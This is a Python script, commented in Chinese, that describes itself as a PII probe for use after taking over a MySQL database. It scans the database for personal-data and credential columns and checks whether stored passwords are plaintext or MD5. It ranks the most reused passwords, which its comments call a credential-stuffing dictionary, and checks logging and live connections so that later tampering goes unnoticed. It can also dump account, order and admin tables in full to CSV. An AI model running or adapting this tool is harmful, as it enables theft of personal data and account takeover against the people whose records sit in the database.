#!/usr/bin/env python3
"""数据库接管后的 PII 穷尽探针（只读）。

用法:
    python3 pii_scan.py --host 1.2.3.4 --user dbmaint --password 'PASS' --db target_db
    python3 pii_scan.py ... --export          # 额外导出命中的核心表 CSV
    python3 pii_scan.py ... --audit           # 改库前置审计（留痕/在线连接/只读位）

只执行 SELECT / SHOW，不写任何一行。
"""
import argparse, csv, os, re, sys

try:
    import pymysql
except ImportError:
    sys.exit("pip install pymysql")

KEYS = ['phone', 'mobile', 'tel', 'id_card', 'idcard', 'cert', 'real_name', 'realname',
        'bank', 'ali_', 'wechat', 'wx_', 'email', 'address', 'name', 'ip', 'device',
        'card', 'account', 'pwd', 'password', 'token', 'secret']


def conn(a):
    return pymysql.connect(host=a.host, port=a.port, user=a.user, password=a.password,
                           database=a.db, connect_timeout=15, charset='utf8mb4')


def scan_columns(cur, db):
    """一次扫全库列名 -> 命中表型。比逐表 describe 快两个数量级。"""
    cur.execute("""SELECT TABLE_NAME, COLUMN_NAME, COLUMN_TYPE
                   FROM information_schema.COLUMNS
                   WHERE TABLE_SCHEMA=%s ORDER BY TABLE_NAME, ORDINAL_POSITION""", (db,))
    per_table = {}
    for t, c, ty in cur.fetchall():
        if any(k in c.lower() for k in KEYS):
            per_table.setdefault(t, []).append(f"{c}({ty})")
    return per_table


def table_sizes(cur, db):
    cur.execute("""SELECT TABLE_NAME, TABLE_ROWS FROM information_schema.TABLES
                   WHERE TABLE_SCHEMA=%s ORDER BY TABLE_ROWS DESC""", (db,))
    return [(t, int(n or 0)) for t, n in cur.fetchall()]


def pw_shape(cur, table='tbl_account', col='password'):
    """明文 vs 哈希：长度分布 + 正则定性。8~13 位扎堆=明文。"""
    try:
        cur.execute(f"SELECT `{col}` FROM `{table}` WHERE `{col}` IS NOT NULL AND `{col}`<>''")
        pws = [r[0] for r in cur.fetchall()]
    except Exception as e:
        return f"  {table}.{col} 读不到: {e}"
    if not pws:
        return f"  {table}.{col} 无数据"

    h32 = sum(1 for p in pws if re.fullmatch(r'[a-f0-9]{32}', str(p)))
    h16 = sum(1 for p in pws if re.fullmatch(r'[a-f0-9]{16}', str(p)))
    out = [f"  {table}.{col}: 总 {len(pws):,} | md5-32 {h32:,} | md5-16 {h16:,} "
           f"| 非哈希(疑似明文) {len(pws) - h32 - h16:,}"]

    cur.execute(f"""SELECT LENGTH(`{col}`) l, COUNT(*) c FROM `{table}`
                   WHERE `{col}`<>'' GROUP BY l ORDER BY c DESC LIMIT 6""")
    out.append("  长度分布: " + ", ".join(f"{l}位×{c:,}" for l, c in cur.fetchall()))

    cur.execute(f"""SELECT `{col}`, COUNT(*) c FROM `{table}`
                   WHERE `{col}`<>'' GROUP BY `{col}` ORDER BY c DESC LIMIT 20""")
    reuse = cur.fetchall()
    cover = sum(c for _, c in reuse)
    out.append(f"  复用 TOP20 覆盖 {cover:,}/{len(pws):,} ({cover*100//len(pws)}%) —— 现成撞库字典")
    return "\n".join(out)


def audit(cur):
    """改库前置审计：改完能不能查出痕迹 + 谁会立刻看到。"""
    lines = ["=== 改库前置审计 ==="]
    for v in ['log_bin', 'general_log', 'slow_query_log', 'read_only', 'super_read_only',
              'secure_file_priv', 'plugin_dir', 'tmpdir']:
        try:
            cur.execute(f"SELECT @@{v}")
            lines.append(f"  {v:<18} {cur.fetchone()[0]}")
        except Exception:
            lines.append(f"  {v:<18} (不存在)")
    try:
        cur.execute("SHOW GRANTS")
        for r in cur.fetchall():
            lines.append(f"  GRANT: {r[0]}")
    except Exception as e:
        lines.append(f"  SHOW GRANTS 失败: {e}")
    cur.execute("SELECT COUNT(*) FROM information_schema.TRIGGERS WHERE TRIGGER_SCHEMA=DATABASE()")
    lines.append(f"  触发器: {cur.fetchone()[0]}（非 0 会连带改其它表）")
    cur.execute("""SELECT COUNT(*) FROM information_schema.REFERENTIAL_CONSTRAINTS
                   WHERE CONSTRAINT_SCHEMA=DATABASE()""")
    lines.append(f"  外键: {cur.fetchone()[0]}")
    cur.execute("""SELECT id,user,host,db,command,time FROM information_schema.PROCESSLIST
                   ORDER BY time DESC LIMIT 15""")
    lines.append("  在线连接（Sleep 的后端连接池=改数据立刻被应用读到）:")
    for r in cur.fetchall():
        lines.append(f"    {r}")
    try:
        cur.execute("SELECT user,host FROM mysql.user ORDER BY user")
        lines.append("  mysql.user: " + ", ".join(f"{u}@{h}" for u, h in cur.fetchall()))
    except Exception:
        pass
    return "\n".join(lines)


def export_wide(cur, tables, outdir, limit_per_table=0):
    os.makedirs(outdir, exist_ok=True)
    written = []
    for t in tables:
        try:
            lim = f" LIMIT {limit_per_table}" if limit_per_table else ""
            cur.execute(f"SELECT * FROM `{t}`{lim}")
            cols = [d[0] for d in cur.description]
            rows = cur.fetchall()
            p = os.path.join(outdir, f"{t}.csv")
            with open(p, 'w', newline='', encoding='utf-8-sig') as f:
                w = csv.writer(f)
                w.writerow(cols)
                for r in rows:
                    w.writerow(['' if v is None else v for v in r])
            written.append((t, len(rows), os.path.getsize(p)))
        except Exception as e:
            written.append((t, -1, str(e)))
    return written


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--host', required=True)
    ap.add_argument('--port', type=int, default=3306)
    ap.add_argument('--user', required=True)
    ap.add_argument('--password', required=True)
    ap.add_argument('--db', required=True)
    ap.add_argument('--pw-table', default='tbl_account')
    ap.add_argument('--pw-col', default='password')
    ap.add_argument('--export', action='store_true')
    ap.add_argument('--outdir', default='./db_export')
    ap.add_argument('--audit', action='store_true')
    a = ap.parse_args()

    c = conn(a)
    cur = c.cursor()

    print("=== 列名扫描（命中 PII 关键词的表） ===")
    hits = scan_columns(cur, a.db)
    for t, cols in hits.items():
        print(f"\n{t}\n   " + ", ".join(cols))
    print(f"\n命中表数: {len(hits)}")

    print("\n=== 行数 TOP15 ===")
    for t, n in table_sizes(cur, a.db)[:15]:
        print(f"  {t:<40} {n:>12,}")

    print("\n=== 密码形态 ===")
    print(pw_shape(cur, a.pw_table, a.pw_col))

    if a.audit:
        print("\n" + audit(cur))

    if a.export:
        print("\n=== 导出 ===")
        priority = [t for t in hits if any(k in t.lower()
                    for k in ('trade', 'order', 'account', 'user', 'admin', 'agent'))]
        for t, n, sz in export_wide(cur, priority or list(hits), a.outdir):
            print(f"  {t:<34} {n:>9} 行  {sz}")

    c.close()


if __name__ == '__main__':
    main()
